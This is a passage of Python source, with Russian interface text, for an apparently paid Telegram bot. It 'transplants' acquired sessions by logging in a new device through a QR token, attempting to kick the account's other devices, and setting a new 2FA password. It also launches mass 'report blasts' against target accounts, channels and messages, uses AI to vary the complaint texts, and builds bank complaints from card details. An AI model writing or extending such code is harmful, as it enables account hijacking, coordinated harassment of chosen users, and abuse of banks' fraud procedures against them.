        log.info("transplant: code via %s — %s", where, code[:2] + "***")
        fut.set_result(code)

    async def _h(event):
        msg = event.message
        _offer(getattr(msg, "text", None) or getattr(msg, "message", None)
               or "", "update", getattr(msg, "date", None))

    client.add_event_handler(_h, _tlev.NewMessage(incoming=True))

    async def _poll_service_code():
        seen_n = -1
        while not fut.done():
            try:
                msgs = await asyncio.wait_for(
                    client.get_messages(777000, limit=5), timeout=12)
                if seen_n < 0:
                    log.info("transplant: 777000 history=%s", len(msgs))
                    seen_n = len(msgs)
                for m in msgs:
                    _offer(getattr(m, "message", None) or "", "poll",
                           getattr(m, "date", None))
                    if fut.done():
                        break
            except asyncio.CancelledError:
                return
            except Exception as e:
                log.warning("transplant: 777000 poll failed: %s", e)
            await asyncio.sleep(5)

    poller = asyncio.create_task(_poll_service_code())
    try:
        return await asyncio.wait_for(fut, timeout=timeout)
    except asyncio.TimeoutError:
        return None
    finally:
        poller.cancel()
        client.remove_event_handler(_h)


async def _transplant_one(sess: Path) -> bool:
    """Полный цикл пересадки одной lolz-сессии. True = успех."""
    from telethon.errors import FloodWaitError, SessionPasswordNeededError
    from telethon.tl.functions.auth import (
        AcceptLoginTokenRequest, ResetAuthorizationsRequest,
    )
    from telethon.tl.types import CodeSettings

    name = sess.stem
    if name in TRANSPLANT_EXCLUDE_STEMS:
        log.info("transplant %s: excluded by name", name)
        return False
    if (TRANSPLANT_READY / f"{name}_new.session").exists():
        if await _ready_new_alive(name):
            log.info("transplant %s: already transplanted — waiting for admin", name)
            await _transplant_archive_source(sess)
            return True
        log.warning("transplant %s: partial _new is not authorized — cleaning",
                    name)
        _transplant_cleanup_partial(TRANSPLANT_READY / f"{name}_new")
    if (SESSIONS_DIR / f"{name}_new.session").exists():
        log.info("transplant %s: new session already in pool — archiving source",
                 name)
        await _transplant_archive_source(sess)
        return True
    async with _transplant_sem:
        api_id, api_hash = random.choice(_TRANSPLANT_API_PAIRS)
        old = TelegramClient(str(sess), api_id, api_hash,
                             system_version="4.16.30-vxCUSTOM")
        try:
            await asyncio.wait_for(old.connect(), timeout=15)
            if not await old.is_user_authorized():
                log.warning("transplant %s: not authorized — archiving", name)
                await old.disconnect()
                await _transplant_archive_source(sess)
                return False
            me = await old.get_me()
            phone = (me.phone or "").lstrip("+")
            if phone in TRANSPLANT_EXCLUDE_PHONES:
                log.info("transplant %s: +%s protected — skip", name, phone)
                await old.disconnect()
                return False
            # 0. backup + verified push BEFORE any destructive step: the
            #    runner disk dies with the job, the repo does not
            if not await _transplant_backup(sess):
                log.warning("transplant %s: backup push failed — abort", name)
                await old.disconnect()
                return False

            # 1. KICK other devices — best effort. Telegram refuses this on
            #    fresh sessions ("session is too new"); QR transplant still
            #    works without it, old devices just stay authorised.
            log.info("transplant %s: kicking other sessions", name)
            try:
                await old(ResetAuthorizationsRequest())
                log.info("transplant %s: other sessions kicked", name)
            except FloodWaitError as e:
                log.warning("transplant %s: kick FloodWait %ss — continuing",
                            name, e.seconds)
            except Exception as e:
                log.warning("transplant %s: kick skipped: %s", name, e)
            await asyncio.sleep(2)

            # 2. QR-вход: новый ключ подтверждает старая сессия, код не нужен
            new_api_id, new_api_hash = random.choice(_TRANSPLANT_API_PAIRS)
            new_path = TRANSPLANT_OUT / f"{name}_new"
            new = TelegramClient(str(new_path), new_api_id, new_api_hash,
                                 system_version="4.16.30-vxCUSTOM")
            try:
                await asyncio.wait_for(new.connect(), timeout=15)
                qr = await asyncio.wait_for(new.qr_login(), timeout=30)
                log.info("transplant %s: qr token exported", name)
                res = await asyncio.wait_for(
                    old(AcceptLoginTokenRequest(token=qr.token)), timeout=30)
                log.info("transplant %s: qr accepted (%s)", name,
                         type(res).__name__)
                try:
                    await asyncio.wait_for(qr.wait(timeout=60), timeout=70)
                except SessionPasswordNeededError:
                    log.info("transplant %s: qr needs cloud password", name)
                    try:
                        await new.sign_in(password=TRANSPLANT_CLOUD_PASS)
                        log.info("transplant %s: cloud password accepted", name)
                    except Exception as pe:
                        log.warning("transplant %s: cloud password failed: "
                                    "%s: %s", name, type(pe).__name__, pe)
                except asyncio.TimeoutError:
                    log.warning("transplant %s: qr wait timed out", name)
                except Exception as e:
                    log.warning("transplant %s: qr wait: %s: %s", name,
                                type(e).__name__, e)
                if not await new.is_user_authorized():
                    log.warning("transplant %s: qr login left session "
                                "unauthorized", name)
                    try:
                        await new.disconnect()
                    except Exception:
                        pass
                    await old.disconnect()
                    _transplant_cleanup_partial(new_path)
                    return False
            except Exception as e:
                log.warning("transplant %s: qr login failed: %s", name, e)
                try:
                    await new.disconnect()
                except Exception:
                    pass
                await old.disconnect()
                _transplant_cleanup_partial(new_path)
                return False
            log.info("transplant %s: new session authorized", name)

            # 4b. prove the new session is the same account before anything
            #     irreversible happens to the old one
            new_me = None
            try:
                new_me = await new.get_me()
            except Exception as e:
                log.warning("transplant %s: get_me on new failed: %s", name, e)
            if not new_me or new_me.id != me.id:
                log.warning("transplant %s: new identity mismatch "
                            "(old %s, new %s) — old kept",
                            name, getattr(me, "id", "?"),
                            getattr(new_me, "id", "?"))
                _transplant_cleanup_partial(new_path)
                try:
                    await new.disconnect()
                except Exception:
                    pass
                await old.disconnect()
                return False

            # 4c. fingerprint json: the bot must reconnect with the SAME
            #     api pair that authorized this session
            fp_new = {"app_id": int(new_api_id), "app_hash": new_api_hash,
                      "device": "Desktop", "sdk": "Windows 10",
                      "app_version": "4.16.30 x64", "lang_code": "en",
                      "system_lang_code": "en-US", "phone": f"+{phone}"}
            try:
                (TRANSPLANT_OUT / f"{name}_new.json").write_text(
                    json.dumps(fp_new, ensure_ascii=False, indent=1),
                    encoding="utf-8")
            except Exception as e:
                log.warning("transplant %s: fp write failed: %s", name, e)

            # 4d. persist the new session to the repo BEFORE logging the old
            #     one out; a failed push leaves BOTH sessions alive
            if not await _persist_paths([f"lolz/_ready/{name}_new.session",
                                        f"lolz/_ready/{name}_new.json"],
                                       f"transplant: {name}_new ready"):
                log.warning("transplant %s: new session push failed — old "
                            "session kept, retry next sweep", name)
                try:
                    await new.disconnect()
                except Exception:
                    pass
                await old.disconnect()
                return False

            # 5. облачный пароль через старую сессию
            try:
                await old.edit_2fa(new_password=TRANSPLANT_CLOUD_PASS, hint="")
                log.info("transplant %s: cloud password set", name)
            except Exception as e:
                log.warning("transplant %s: 2fa set failed: %s", name, e)

            # 6. источник НЕ гасим. Проверено на пяти аккаунтах 22.11:
            #    child, рождённый через AcceptLoginToken, умирает вместе с
            #    сессией, подтвердившей токен. log_out сразу после QR убивает
            #    обоих, и аккаунт теряется целиком. Файл уходит из lolz в
            #    _done (архив), ключ остаётся живым, пока child не проверен.
            try:
                await old.disconnect()
            except Exception:
                pass
            await _transplant_archive_source(sess)
            try:
                await new.disconnect()
            except Exception:
                pass
            await push_send_log(
                "Пересадка lolz",
                [f"✅ <code>{html_mod.escape(name)}_new</code> — +{phone}",
                 "🔁 источник в _done (не погашен), облачный пароль стоит"])
            ready = len(list(TRANSPLANT_READY.glob("*_new.session")))
            await notify_admin_ready(name, phone, ready)
            log.info("transplant %s: done → lolz/_ready/%s_new.session",
                     name, name)
            return True
        except Exception as e:
            log.error("transplant %s: unexpected: %s", name, e)
            try:
                await old.disconnect()
            except Exception:
                pass
            return False


async def transplant_loop() -> None:
    if os.getenv("TRANSPLANT_WORKER", "0") != "1":
        log.info("transplant worker: off in the bot process "
                 "(lolz-transplant workflow owns it)")
        return
    log.info("transplant worker: sweep every %ss", TRANSPLANT_INTERVAL)
    await asyncio.sleep(TRANSPLANT_START_DELAY)
    while True:
        try:
            sessions = _transplant_due_list()
            if sessions:
                log.info("transplant: %d lolz sessions due", len(sessions))
                for s in sessions:
                    try:
                        res = await _transplant_one(s)
                    except Exception as e:
                        log.warning("transplant %s crashed: %s", s.stem, e)
                        res = False
                    await _transplant_mark(s, res is True)
                moved = await add_ready_to_pool()
                if moved:
                    log.info("transplant: pooled %s", ", ".join(moved))
        except asyncio.CancelledError:
            return
        except Exception as e:
            log.warning("transplant loop: %s", e)
        await asyncio.sleep(TRANSPLANT_INTERVAL)


# ── one active report blast per method, across all users ──
METHOD_BUSY: dict[str, asyncio.Task] = {}


def method_busy(method: str) -> bool:
    task = METHOD_BUSY.get(method)
    return bool(task is not None and not task.done())


def method_busy_wait_text(method: str, hint: str = "и попробуй ещё раз.") -> str:
    label = METHODS.get(method, {}).get("l", method)
    return (f"⏳ <b>Метод «{html_mod.escape(str(label))}» занят.</b>\n"
            f"Предыдущая жалоба ещё отправляется. "
            f"Подожди, пока она закончится, {hint}")


METHOD_CAP_SEC = int(os.getenv("METHOD_CAP_SEC") or "900")
SNOS_CAP_SEC = int(os.getenv("SNOS_CAP_SEC") or "900")
# mail walks every inbox in chunks (190 letters, 8 sockets), it legitimately
# needs longer than a session blast
METHOD_CAPS = {"mail": 1800, "web": 1500, "telegraph": 1200, "dsa": 180,
               "message": 360, "bot": 360, "account": 420,
               "channel": 300, "combined": 360, "auto": 360,
               "universal": 1800}


def method_cap(method: str) -> int:
    return int(METHOD_CAPS.get(method) or METHOD_CAP_SEC)


class MethodTimeout(asyncio.TimeoutError):
    """Wall clock hit: the screen and the log show a human line, not a
    traceback. The old bare TimeoutError surfaced as
    'TimeoutError: message: 120s cap' in the report details."""

    def __init__(self, method: str, cap: int):
        super().__init__(f"остановлено по таймауту {cap} с · {method}")
        self.method = method
        self.cap = cap


async def _capped(method: str, coro, cap: int):
    """Hard wall clock for one blast. A dead pin used to keep the progress
    screen counting for an hour - the method slot must always come back.
    asyncio.wait (not wait_for) so a coroutine that swallows cancellation
    cannot pin the wrapper forever."""
    task = asyncio.ensure_future(coro)
    done, _pending = await asyncio.wait({task}, timeout=cap)
    if task in done:
        return task.result()
    task.cancel()
    log.error("method %s hit the %ds cap - cancelled", method, cap)
    try:
        await push_send_log("Таймаут метода", [
            f"⛔️ <code>{html_mod.escape(method)}</code> остановлен "
            f"через {cap} сек — сессии или прокси не отвечают"])
    except Exception:
        pass
    raise MethodTimeout(method, cap)


async def _stats_wrap(method: str, coro, cap: int, target: str):
    try:
        res = await _capped(method, coro, cap)
    except Exception:
        if target:
            _target_stat_add(target, 0, 1)
        _user_stat_add(0)
        raise
    if target:
        if isinstance(res, dict):
            _target_stat_add(target, res.get("ok") or 0, res.get("fail") or 0)
        elif isinstance(res, (list, tuple)):
            _ok = sum(1 for r in res if isinstance(r, dict) and r.get("ok"))
            _target_stat_add(target, _ok, len(res) - _ok)
    _ok = 0
    if isinstance(res, dict):
        _ok = int(res.get("ok") or 0)
    elif isinstance(res, (list, tuple)):
        _ok = sum(1 for r in res if isinstance(r, dict) and r.get("ok"))
    _user_stat_add(_ok)
    return res


def track_report(method: str, coro, target: str = "") -> asyncio.Task | None:
    """Claim the method slot atomically; None = ask the user to wait."""
    if method_busy(method):
        try:
            coro.close()
        except Exception:
            pass
        return None
    task = asyncio.create_task(
        _stats_wrap(method, coro, method_cap(method), target))
    METHOD_BUSY[method] = task

    def _release(done: asyncio.Task) -> None:
        if METHOD_BUSY.get(method) is done:
            METHOD_BUSY.pop(method, None)

    task.add_done_callback(_release)
    return task


# ── user ranks & weekly top (admin preview) ─────────────
USER_STATS_FILE = Path(__file__).parent / "user_stats.json"
RANKS = [(0, "Стажёр", "🎖"), (10, "Жрец", "🧿"),
         (25, "Гробовщик", "⚰"), (60, "Легенда", "👑")]


def _current_uid() -> int:
    """uid from the launch context tag set by set_current_user."""
    m = re.search(r"\(\s*id\s+(\d+)\s*\)", get_current_user())
    return int(m.group(1)) if m else 0


def _user_stat_add(ok: int) -> None:
    """One blast recorded for whoever launched it: wins, streaks and a
    rolling ISO-week bucket for the weekly top."""
    uid = _current_uid()
    if not uid:
        return
    data = {}
    try:
        if USER_STATS_FILE.exists():
            data = json.loads(USER_STATS_FILE.read_text(encoding="utf-8"))
    except Exception:
        data = {}
    rec = data.get(str(uid)) or {}
    week = time.strftime("%G-W%V")
    if rec.get("week") != week:
        rec = {k: v for k, v in rec.items() if k == "best"}
        rec["week"], rec["week_blasts"], rec["week_wins"] = week, 0, 0
    day = _msk_day()
    if rec.get("day") != day:
        rec["day"], rec["day_blasts"], rec["day_wins"] = day, 0, 0
    rec["blasts"] = int(rec.get("blasts") or 0) + 1
    rec["week_blasts"] = int(rec.get("week_blasts") or 0) + 1
    rec["day_blasts"] = int(rec.get("day_blasts") or 0) + 1
    if int(ok or 0) > 0:
        rec["wins"] = int(rec.get("wins") or 0) + 1
        rec["week_wins"] = int(rec.get("week_wins") or 0) + 1
        rec["day_wins"] = int(rec.get("day_wins") or 0) + 1
        rec["streak"] = int(rec.get("streak") or 0) + 1
        rec["best"] = max(int(rec.get("best") or 0), rec["streak"])
    else:
        rec["streak"] = 0
    rec["last"] = int(time.time())
    data[str(uid)] = rec
    try:
        _atomic_write_text(USER_STATS_FILE,
                           json.dumps(data, ensure_ascii=False, indent=1))
        commit_file_to_repo("user_stats.json", "user stats", cooldown=0)
    except Exception:
        pass


def _ustats_get(uid: int) -> dict:
    try:
        data = json.loads(USER_STATS_FILE.read_text(encoding="utf-8"))
        return data.get(str(uid)) or {}
    except Exception:
        return {}


def rank_for(wins: int) -> tuple[str, str, int, int]:
    """(icon, title, current floor, next floor) — next floor 0 = top rank."""
    cur = RANKS[0]
    for r in RANKS:
        if wins >= r[0]:
            cur = r
    i = RANKS.index(cur)
    nxt = RANKS[i + 1][0] if i + 1 < len(RANKS) else 0
    return cur[2], cur[1], cur[0], nxt


def _rank_bar(wins: int) -> str:
    icon, title, floor, nxt = rank_for(wins)
    if not nxt:
        return f"{icon} <b>{title}</b> — вершина"
    span = max(nxt - floor, 1)
    filled = max(0, min(10, int(10 * (wins - floor) / span)))
    return (f"{icon} <b>{title}</b> "
            + "▰" * filled + "▱" * (10 - filled)
            + f"  {wins}/{nxt}")


@router.message(Command("rank"))
async def cmd_rank(msg: Message):
    if not (msg.from_user and user_is_admin(msg.from_user.id)):
        return
    rec = _ustats_get(msg.from_user.id)
    wins = int(rec.get("wins") or 0)
    line = (bq(f"<b>{NAME}</b> — 🎖 Ранг")
            + f"\n\n{_rank_bar(wins)}"
            + f"\n\n📊 прогоны: <b>{int(rec.get('blasts') or 0)}</b>"
              f" · победные: <b>{wins}</b>"
            + f"\n🔥 стрик: <b>{int(rec.get('streak') or 0)}</b>"
              f" · рекорд: <b>{int(rec.get('best') or 0)}</b>")
    await msg.answer(_cx(line), parse_mode=ParseMode.HTML)


@router.message(Command("top"))
async def cmd_top(msg: Message):
    """Weekly top by wins; displayed through rank titles — no nicknames."""
    if not (msg.from_user and user_is_admin(msg.from_user.id)):
        return
    try:
        data = json.loads(USER_STATS_FILE.read_text(encoding="utf-8"))
    except Exception:
        data = {}
    week = time.strftime("%G-W%V")
    rows = []
    for uid, v in data.items():
        if v.get("week") != week:
            continue
        rows.append((int(v.get("week_wins") or 0),
                     int(v.get("week_blasts") or 0), uid))
    rows.sort(reverse=True)
    if not rows:
        await msg.answer(_cx(bq(f"<b>{NAME}</b> — 📊 Топ недели")
                             + "\n\nза эту неделю пока пусто"),
                         parse_mode=ParseMode.HTML)
        return
    lines = []
    for i, (w, b, uid) in enumerate(rows[:5], 1):
        rec = data.get(uid) or {}
        icon, title, _f, _n = rank_for(int(rec.get("wins") or 0))
        medal = {1: "🥇", 2: "🥈", 3: "🥉"}.get(i, "▫️")
        lines.append(f"{medal} {icon} <b>{title}</b> — побед {w}/{b}")
    await msg.answer(_cx(bq(f"<b>{NAME}</b> — 📊 Топ недели (по победам)")
                         + "\n\n" + "\n".join(lines)),
                     parse_mode=ParseMode.HTML)


async def report_gate_block(uid: int, method: str) -> str | None:
    """Shared launch gate: subscription, active blast, wash, 20min CD.
    Admin skips cooldowns but never jumps a running blast."""
    if method_busy(method):
        return method_busy_wait_text(method)
    if user_is_admin(uid):
        return None
    # the sub gate used to live only on the «Запуск» button: an old
    # confirmation screen (FSM survives restarts) fired reports after the
    # subscription had already expired
    _q, _u = sub_quality(load_subs(), uid)
    if _q not in ("forever", "active", "premium"):
        return ("🔒 Подписка закончилась. Открой /start → Подписка, "
                "чтобы продолжить.")
    if await wash_active_seconds():
        return "Сессии на данный момент обновляются. Подождите 5 минут."
    _cd = await method_cooldown_left(uid, method)
    if _cd:
        return f"Метод доступен через {_cd} сек. Дай сессиям отдохнуть."
    await method_cooldown_set(uid, method)
    return None


async def _account_log_after(msg: Message, target: dict, task) -> None:
    """Ждёт отправку профильной жалобы и присылает файл-лог с итогом."""
    try:
        res = await task
    except Exception as e:
        res = {"ok": 0, "fail": 1, "total": 1,
               "details": [{"name": "worker", "proxy": "-", "ok": False,
                            "err": (str(e) if isinstance(e, asyncio.TimeoutError)
                                    else f"{type(e).__name__}: {e}")}]}
    ok = int(res.get("ok") or 0)
    total = int(res.get("total") or 0)
    LOGS_DIR.mkdir(exist_ok=True)
    stamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    path = LOGS_DIR / f"report_account_{stamp}.txt"
    lines = [
        "Arch V3 — журнал отправки",
        f"Дата: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}",
        "Метод: Аккаунт",
        f"Цель: {target['raw']}",
        "Схема: Другое → Прочее",
        f"От: {msg.from_user.full_name} (id {msg.from_user.id})",
        f"Итог: {ok}/{total} жалоб",
        "",
        "─── детали ───",
    ]
    for d in res.get("details") or []:
        mark = "✅" if d.get("ok") else "❌"
        line = f"{mark} {d.get('name')}"
        if not d.get("ok") and d.get("err"):
            line += f" | {d['err']}"
        lines.append(line)
    try:
        path.write_text("\n".join(lines), encoding="utf-8")
    except Exception as e:
        log.warning("account log write failed: %s", e)
        return
    await send_log_file(msg.bot, path,
                        f"\U0001f4c4 \u041b\u043e\u0433 \u00b7 "
                        f"\u0410\u043a\u043a\u0430\u0443\u043d\u0442 \u00b7 "
                        f"{ok}/{total}",
                        msg.chat.id, kb_main(msg.from_user.id))


@router.message(Report.target)
async def got_target(msg: Message, state: FSMContext):
    _m = (await state.get_data()).get("method")
    if _m == "reg" or str(_m or "").startswith("reg_"):
        raw = (msg.text or "").strip()
        target = {"raw": raw, "entity": raw, "msg_id": None, "type": "url"}
        if not re.match(r"^https?://", raw, re.I):
            target = parse_target(raw)
            if not target["entity"]:
                await msg.answer(_cx(
                    "❌ Нужна ссылка <code>https://…</code>, "
                    "@username или t.me/…"), parse_mode=ParseMode.HTML)
                return
        await state.update_data(target=target, comment="", variants=None)
        await msg.answer(_cx(reg_text_card(target["raw"])),
                         parse_mode=ParseMode.HTML)
        await state.set_state(Report.comment)
        return
    if _m == "account":
        target = parse_target(msg.text or "")
        if not target["entity"]:
            await msg.answer("❌ Неверная цель. Пришли @username.")
            return
        _block = await report_gate_block(msg.from_user.id, "account")
        if _block:
            await msg.answer(_block, parse_mode=ParseMode.HTML)
            return
        _acct_task = track_report("account", fire_account_strike(
            target["entity"], PROFILE_REPORT_TEXT, reason_key="spam"),
            target=target["entity"])
        if _acct_task is None:
            await msg.answer(_cx(method_busy_wait_text(
                "account", "и пришли цель ещё раз.")), parse_mode=ParseMode.HTML)
            return
        asyncio.create_task(_account_log_after(msg, target, _acct_task))
        await state.clear()
        await msg.answer(_cx(
            bq(f"<b>{NAME}</b>  —  👤 Аккаунт")
            + f"\n\n🎯 Цель: <code>{html_mod.escape(str(target['raw']))}</code>"
            + "\n\nЖалоба запущена — лог придёт отдельным файлом."),
            parse_mode=ParseMode.HTML)
        return
    if _m == "session":
        parts = (msg.text or "").split()
        uname = parts[0].lstrip("@") if parts else ""
        phone = _norm_phone(parts[1]) if len(parts) > 1 else ""
        if not uname or not phone:
            await msg.answer(_cx("\u274c \u041d\u0443\u0436\u043d\u043e: <code>@username +79991234567</code>"),
                             parse_mode=ParseMode.HTML)
            return
        await state.update_data(
            target={"raw": f"@{uname} {phone}", "entity": uname,
                    "msg_id": None, "type": "session", "phone": phone})
        await state.update_data(comment="")
        data = await state.get_data()
        await msg.answer(_cx(summary_text(data)), parse_mode=ParseMode.HTML,
                         reply_markup=kb_confirm())
        await state.set_state(Report.confirm)
        return
    if _m == "code":
        phone = _norm_phone(msg.text or "")
        if not phone:
            await msg.answer(_cx("\u274c \u041D\u0443\u0436\u0435\u043D \u043D\u043E\u043C\u0435\u0440: <code>+79991234567</code>"),
                             parse_mode=ParseMode.HTML)
            return
        await state.update_data(target={"raw": phone, "entity": phone,
                                        "msg_id": None, "type": "phone"})
        data = await state.get_data()
        data["comment"] = ""
        await state.update_data(comment="")
        await msg.answer(_cx(summary_text(data)), parse_mode=ParseMode.HTML,
                         reply_markup=kb_confirm())
        await state.set_state(Report.confirm)
        return
    target = parse_target(msg.text or "")
    if not target["entity"]:
        await msg.answer("\u274c \u041D\u0435\u0432\u0435\u0440\u043D\u0430\u044F \u0446\u0435\u043B\u044C. \u041F\u043E\u043F\u0440\u043E\u0431\u0443\u0439\u0442\u0435 \u0441\u043D\u043E\u0432\u0430.")
        return
    if _m == "message" and not target.get("msg_id"):
        await msg.answer(_cx("❌ Нужна ссылка на сообщение."),
                         parse_mode=ParseMode.HTML)
        return
    if _m == "telegraph" and not re.search(r"(telegra\.ph|graph\.org)",
                                           msg.text or "", re.I):
        await msg.answer(_cx("❌ Нужна ссылка на статью telegra.ph."),
                         parse_mode=ParseMode.HTML)
        return
    if _m == "channel":
        await state.update_data(target=target, comment="", variants=None)
        data = await state.get_data()
        await msg.answer(_cx(summary_text(data)), parse_mode=ParseMode.HTML,
                         reply_markup=kb_confirm())
        await state.set_state(Report.confirm)
        return
    if _m == "bot":
        rk = (await state.get_data()).get("reason") or "personal"
        tpl = bot_reason_text(rk)
        # the choice is offered for EVERY reason, not only "other"
        await state.update_data(target=target, comment=tpl, variants=[tpl])
        await msg.answer(_cx(
            bq(f"<b>{NAME}</b>  —  \U0001f916 Bot")
            + f"\n\n\U0001f4c4 <b>Шаблон:</b> <i>{html_mod.escape(tpl[:180])}</i>"
            + "\n\n✍️ Свой текст — напиши жалобу сам, "
              "или оставь готовый шаблон кнопкой ниже."),
            parse_mode=ParseMode.HTML,
            reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                [_btn(text="\U0001f4c4 Шаблон", callback_data="bot:tpl"),
                 _btn(text="\u270d️ Свой текст", callback_data="cmt:custom")],
                [_btn(text="\u2b05️ Назад", callback_data="back:reasons")],
            ]))
        await state.set_state(Report.comment)
        return
    if _m == "universal":
        if not (msg.from_user and user_is_admin(msg.from_user.id)):
            await state.clear()
            return
        await state.update_data(target=target, comment="", variants=None)
        data = await state.get_data()
        await msg.answer(_cx(summary_text(data)), parse_mode=ParseMode.HTML,
                         reply_markup=kb_confirm())
        await state.set_state(Report.confirm)
        return
    if (has_premium(load_subs(), msg.from_user.id)
            and _m not in ("code", "mail")):
        await state.update_data(target=target)
        await msg.answer(
            _cx(bq(f"<b>{NAME}</b>")
                + "\n\n\u270d\ufe0f <b>\u0422\u0435\u043a\u0441\u0442 \u0436\u0430\u043b\u043e\u0431\u044b:</b>"
                + "\n\n\U0001f916 \u0418\u0418 \u2014 8 \u0443\u043d\u0438\u043a\u0430\u043b\u044c\u043d\u044b\u0445 "
                  "\u0442\u0435\u043a\u0441\u0442\u043e\u0432 \u043f\u043e \u0441\u043e\u0434\u0435\u0440\u0436\u0438\u043c\u043e\u043c\u0443 "
                  "\u0441\u043e\u043e\u0431\u0449\u0435\u043d\u0438\u044e"
                + "\n\u270d\ufe0f \u0421\u0432\u043e\u0439 \u2014 \u043d\u0430\u043f\u0438\u0448\u0435\u0448\u044c "
                  "\u0442\u0435\u043a\u0441\u0442 \u0441\u0430\u043c"),
            parse_mode=ParseMode.HTML,
            reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                [_btn(text="\U0001f916 \u0418\u0418 (8 \u0442\u0435\u043a\u0441\u0442\u043e\u0432)",
                                      callback_data="txt:ai")],
                [_btn(text="\u270d\ufe0f \u0421\u0432\u043e\u0439 \u0442\u0435\u043a\u0441\u0442",
                                      callback_data="txt:custom")],
            ]))
        await state.set_state(Report.text_choice)
        return
    await state.update_data(target=target, comment="")
    # text step: user picks their own complaint text or the auto template pool
    data = await state.get_data()
    await msg.answer(_cx(comment_step_text(data)),
                     parse_mode=ParseMode.HTML,
                     reply_markup=kb_comment_step())
    await state.set_state(Report.comment)


@router.callback_query(Report.bank, F.data.startswith("bank:"))
async def got_bank(cb: CallbackQuery, state: FSMContext):
    key = cb.data.split(":", 1)[1]
    if key not in BANK_NAMES:
        await cb.answer("\u274c", show_alert=True)
        return
    await state.update_data(bank=key)
    await ui_edit(cb.message, _cx((
            bq(f"<b>{NAME}</b>")
            + f"\n\n\U0001f3e6 <b>{BANK_NAMES[key]}</b>\n\n"
            + "\U0001f4b3 \u041f\u0440\u0438\u0448\u043B\u0438 <b>\u0434\u0430\u043D\u043D\u044B\u0435 \u043A\u0430\u0440\u0442\u044B</b> \u043E\u0434\u043D\u0438\u043C \u0441\u043E\u043E\u0431\u0449\u0435\u043D\u0438\u0435\u043C:\n"
            + "\u2022 <code>4276 3801 2345 6789, 12/27, \u0418\u0432\u0430\u043D\u043E\u0432 \u0418.</code>"
        )), InlineKeyboardMarkup(inline_keyboard=[
            [_btn(text="⬅️ \u041D\u0430\u0437\u0430\u0434", callback_data="back:methods")],
        ]))
    await state.set_state(Report.bank_card)
    await cb.answer()


@router.message(Report.bank_card)
async def got_bank_card(msg: Message, state: FSMContext):
    data = await state.get_data()
    bank = data.get("bank", "tbank")
    card = (msg.text or "").strip()
    if not card:
        await msg.answer(_cx("\u274c \u041F\u0443\u0441\u0442\u043E. \u041F\u0440\u0438\u0448\u043B\u0438 \u0434\u0430\u043D\u043D\u044B\u0435 \u043A\u0430\u0440\u0442\u044B."),
                         parse_mode=ParseMode.HTML)
        return
    complaint = BANK_COMPLAINT.format(bank=BANK_NAMES[bank], card=card)
    try:
        await msg.delete()
    except Exception:
        pass
    set_current_user(f"{msg.from_user.full_name} ( id {msg.from_user.id} )")
    await msg.answer(_cx(
        bq(f"<b>{NAME}</b>  \u00b7  \U0001f3e6 \u0417\u0430\u044F\u0432\u043A\u0430 \u0433\u043E\u0442\u043E\u0432\u0430")
        + "\n\n\u0411\u0430\u043D\u043A: <b>" + BANK_NAMES[bank] + "</b>"
        + "\n\u0421\u0440\u043E\u043A \u043F\u043E 115-\u0424\u0417 \u2014 \u0434\u043E 3 \u0440\u0430\u0431\u043E\u0447\u0438\u0445 \u0434\u043D\u0435\u0439."),
        parse_mode=ParseMode.HTML)
    await msg.answer(_cx(
        "<code>" + html_mod.escape(complaint) + "</code>"),
        parse_mode=ParseMode.HTML)
    await push_send_log(
        "\u0411\u0430\u043D\u043A-\u0437\u0430\u044F\u0432\u043A\u0430 (115-\u0424\u0417)",
        [f"\U0001f3e6 {BANK_NAMES[bank]}",
         f"\U0001f4b3 <code>{html_mod.escape(card)}</code>",
         f"\U0001f464 {html_mod.escape(msg.from_user.full_name)} (<code>{msg.from_user.id}</code>)"])
    await state.clear()


@router.callback_query(Report.text_choice, F.data == "txt:custom")
async def txt_custom(cb: CallbackQuery, state: FSMContext):
    data = await state.get_data()
    await state.set_state(Report.comment)
    try:
        await safe_edit(cb.message, _cx(comment_step_text(data)),
                        parse_mode=ParseMode.HTML,
                        reply_markup=kb_comment_step())
    except Exception:
        pass
    await cb.answer()


@router.callback_query(Report.text_choice, F.data == "txt:ai")
async def txt_ai(cb: CallbackQuery, state: FSMContext):
    await cb.answer()
    try:
        await safe_edit(cb.message,
                        _cx("\U0001f916 \u0413\u0435\u043d\u0435\u0440\u0438\u0440\u0443\u044e "
                            "8 \u0443\u043d\u0438\u043a\u0430\u043b\u044c\u043d\u044b\u0445 "
                            "\u0442\u0435\u043a\u0441\u0442\u043e\u0432\u2026"),
                        parse_mode=ParseMode.HTML)
    except Exception:
        pass
    d = await state.get_data()
    target = d.get("target")
    if not target:
        await cb.answer("\u041d\u0430\u0436\u043c\u0438 \u00ab\u0417\u0430\u043f\u0443\u0441\u043a\u00e9 \u0437\u0430\u043d\u043e\u0432\u043e", show_alert=True)
        return
    try:
        from free_llm import generate_complaint_variants
        rk = d.get("reason") or "other"
        key = f"{target.get('raw')}|{rk}"
        variants = _VARIANTS_CACHE.get(key)
        if not variants:
            body = _BODY_CACHE.get(key)
            if body is None:
                body = await fetch_message_body(target["entity"],
                                                target.get("msg_id"))
                if not body:
                    body = str(target.get("raw") or "")
                _BODY_CACHE[key] = body
            variants = await asyncio.wait_for(
                generate_complaint_variants(
                    REASONS.get(rk, REASONS["other"])["l"], "", body),
                timeout=50)
            _VARIANTS_CACHE[key] = variants
        await state.update_data(variants=variants, comment=variants[0])
        await cb.message.answer(_cx(summary_text(await state.get_data())),
                                parse_mode=ParseMode.HTML,
                                reply_markup=kb_confirm())
        await state.set_state(Report.confirm)
    except asyncio.TimeoutError:
        await cb.message.answer(
            "\u26a0\ufe0f \u0413\u0435\u043d\u0435\u0440\u0430\u0446\u0438\u044f "
            "\u043d\u0435 \u0443\u0441\u043f\u0435\u043b\u0430. "
            "\u041d\u0430\u0436\u043c\u0438 \u00ab\u0421\u0432\u043e\u0439 \u0442\u0435\u043a\u0441\u0442\u00e9 "
            "\u0438\u043b\u0438 \u043f\u043e\u043f\u0440\u043e\u0431\u0443\u0439 "
            "\u0418\u0418 \u0435\u0449\u0435 \u0440\u0430\u0437.")
    except Exception as e:
        log.warning("premium variants failed: %s", e)
        await cb.message.answer(
            f"\u26a0\ufe0f {type(e).__name__}. "
            "\u0412\u044b\u0431\u0435\u0440\u0438 \u00ab\u0421\u0432\u043e\u0439 "
            "\u0442\u0435\u043a\u0441\u0442\u00e9.")


@router.callback_query(Report.reason, F.data.startswith("regc:"))
async def got_reg_country(cb: CallbackQuery, state: FSMContext):
